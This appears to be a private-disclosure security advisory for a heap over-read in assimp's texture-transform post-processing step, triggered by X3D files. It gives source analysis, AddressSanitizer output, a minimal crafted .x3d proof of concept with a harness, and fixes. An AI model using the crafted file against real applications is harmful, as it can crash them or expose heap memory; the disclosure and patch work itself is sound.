# assimp: heap-buffer-overflow (out-of-bounds read) in `TextureTransformStep::Execute` when a material property is shorter than `aiTextureMapMode`

**Date:** 2026-11-06
**Target:** assimp 6.0.5 — `code/PostProcessing/TextureTransform.cpp`, affected code still present on current `master`
**Reporter:** Xinyu.Su — Information Engineering University, Zhengzhou, China (xinyu.su@zut.edu.cn)
**Status:** Reported privately 2026-11-06 through GitHub Security Advisory `GHSA-jp22-h63g-mxc8`; advisory state `triage`, no maintainer response as of 2026-12-10
**Classification:** CWE-125 (Out-of-bounds Read) / CWE-704 (Incorrect Type Conversion or Cast)
**CVSS v3.1:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:N/A:L` = **5.4 Medium**

---

## 1. Summary

The X3D importer writes the material properties `$tex.mapmodeu` and `$tex.mapmodev` as 1-byte boolean values (`X3DImporter_Postprocess.cpp:201-202`), while `TextureTransformStep::Execute` reads them as a 4-byte `aiTextureMapMode` without checking `mDataLength` (`TextureTransform.cpp:236` and `:239`). Any `.x3d` file whose material carries an `<ImageTexture>` therefore triggers a deterministic 3-byte heap over-read whenever the post-processing step `aiProcess_TransformUVCoords` is enabled.

## 2. Details

Consumer, `code/PostProcessing/TextureTransform.cpp:235-240` — no length validation on either branch:

```cpp
else if ( !::strcmp( prop2->mKey.data, "$tex.mapmodeu")) {
    info.mapU = *((aiTextureMapMode*)prop2->mData);   // line 236 — no length check
}
else if ( !::strcmp( prop2->mKey.data, "$tex.mapmodev")) {
    info.mapV = *((aiTextureMapMode*)prop2->mData);   // line 239 — no length check
}
```

Producer, `code/AssetLib/X3D/X3DImporter_Postprocess.cpp:201-202`, with `bool RepeatS; bool RepeatT;` declared in `X3DImporter_Node.hpp:320-321`:

```cpp
taimat.AddProperty(&tnetex.RepeatS, 1, AI_MATKEY_MAPPINGMODE_U_DIFFUSE(0));
taimat.AddProperty(&tnetex.RepeatT, 1, AI_MATKEY_MAPPINGMODE_V_DIFFUSE(0));
```

`aiMaterial::AddProperty<T>()` allocates `pNumValues * sizeof(TYPE)` (`include/assimp/material.inl:228-233`), so the stored payload is exactly 1 byte while the consumer casts it to an enum and reads 4 — a 3-byte heap over-read on every X3D asset that has a texture.

The adjacent `$tex.uvtrafo` branch in the same loop *does* validate the length (`TextureTransform.cpp:243`: `if (prop2->mDataLength >= sizeof(aiUVTransform))`); the `mapmodeu` / `mapmodev` branches are missing the same guard. The type mismatch is what makes the missing guard reachable on ordinary, well-formed input rather than only on a malformed file.

Observed on a `-DNDEBUG` release build with AddressSanitizer (so not an assertion artefact), 3/3 reproductions:

```text
==349790==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x5020000001b0
READ of size 4 at 0x5020000001b0 thread T0
    #0 Assimp::TextureTransformStep::Execute(aiScene*)
       code/PostProcessing/TextureTransform.cpp:236:37
    #1 Assimp::BaseProcess::ExecuteOnScene(Assimp::Importer*)
       code/Common/BaseProcess.cpp:82:9
    #2 Assimp::Importer::ApplyPostProcessing(unsigned int)
       code/Common/Importer.cpp:844:22
    #3 Assimp::Importer::ReadFile(char const*, unsigned int)
       code/Common/Importer.cpp:753:13

0x5020000001b1 is located 0 bytes after 1-byte region [0x5020000001b0,0x5020000001b1)
allocated by thread T0 here:
    #1 aiMaterial::AddBinaryProperty(...) code/Material/MaterialSystem.cpp:536:20
    #2 aiMaterial::AddProperty<bool>(...) include/assimp/material.inl:232:12
    #3 Assimp::X3DImporter::Postprocess_BuildMaterial(...)
       code/AssetLib/X3D/X3DImporter_Postprocess.cpp:201:20
```

## 3. Proof of concept

`poc.x3d` in `pocs/` is the 204-byte input; a material carrying an `<ImageTexture>` is all it takes:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<X3D profile="Immersive" version="3.0">
<Scene>
<Shape>
<Appearance>
<Material/>
<ImageTexture url='"a.png" "b.png"'/>
</Appearance>
<Box/>
</Shape>
</Scene>
</X3D>
```

Build assimp 6.0.5 with AddressSanitizer, then run either an application that calls `ReadFile()` with `aiProcess_TransformUVCoords`:

```cpp
#include <assimp/Importer.hpp>
#include <assimp/postprocess.h>
int main() {
    Assimp::Importer imp;
    imp.ReadFile("poc.x3d",
                 aiProcess_TransformUVCoords | aiProcess_ValidateDataStructure);
}
```

or the assimp CLI with a preset that includes the step:

```text
$ assimp info poc.x3d
```

Expected: an AddressSanitizer heap-buffer-overflow, `READ of size 4`, at `TextureTransform.cpp:236`, on a 1-byte region allocated by `X3DImporter_Postprocess.cpp:201`. Reproduces 3/3 runs.

## 4. Impact

A 4-byte read is performed on a 1-byte heap allocation; the 3 bytes past the allocation are used as `aiTextureMapMode` values that drive UV-coordinate rewrites for every mesh referencing the material.

Any application importing untrusted `.x3d` models with `aiProcess_TransformUVCoords` enabled is affected — that flag is part of the `aiProcessPreset_TargetRealtime_Quality` / `_MaxQuality` pipelines used by most viewers, converters and asset pipelines. Consequences:

- **Denial of service.** If the 1-byte allocation ends a heap page, the read crosses into unmapped memory and the process dies with `SIGSEGV`.
- **Logic corruption / minor information disclosure.** Attacker-influenced heap garbage flows into computed texture coordinates and is observable in the output.

No write primitive was observed: this is an over-read only, not memory corruption and not code execution.

## 5. Remediation

Guard the consumer, mirroring the `$tex.uvtrafo` branch directly below:

```cpp
else if (!::strcmp(prop2->mKey.data, "$tex.mapmodeu")) {
    if (prop2->mDataLength >= sizeof(aiTextureMapMode))
        info.mapU = *((aiTextureMapMode*)prop2->mData);
}
```

and fix the producer so that the stored type matches the documented contract:

```cpp
int repeatS = tnetex.RepeatS ? aiTextureMapMode_Wrap : aiTextureMapMode_Clamp;
taimat.AddProperty(&repeatS, 1, AI_MATKEY_MAPPINGMODE_U_DIFFUSE(0));
```

The same unchecked pattern also exists for `$tex.uvwsrc` (`TextureTransform.cpp:229`, `*((int*)prop2->mData)`) and should be audited in the same pass.

## 6. Disclosure timeline

| Date | Event |
|------|-------|
| 2026-11-06 | Reported privately to the assimp maintainers via GitHub Security Advisory `GHSA-jp22-h63g-mxc8` |
| 2026-12-10 | Advisory still in `triage`; no maintainer response or comment (34 days) |
| 2027-02-04 | Disclosure deadline (90 days after report) if no fix or response is provided |

## 7. Credit

Discovered and documented by Xinyu.Su ([xy-su17](https://github.com/xy-su17)).
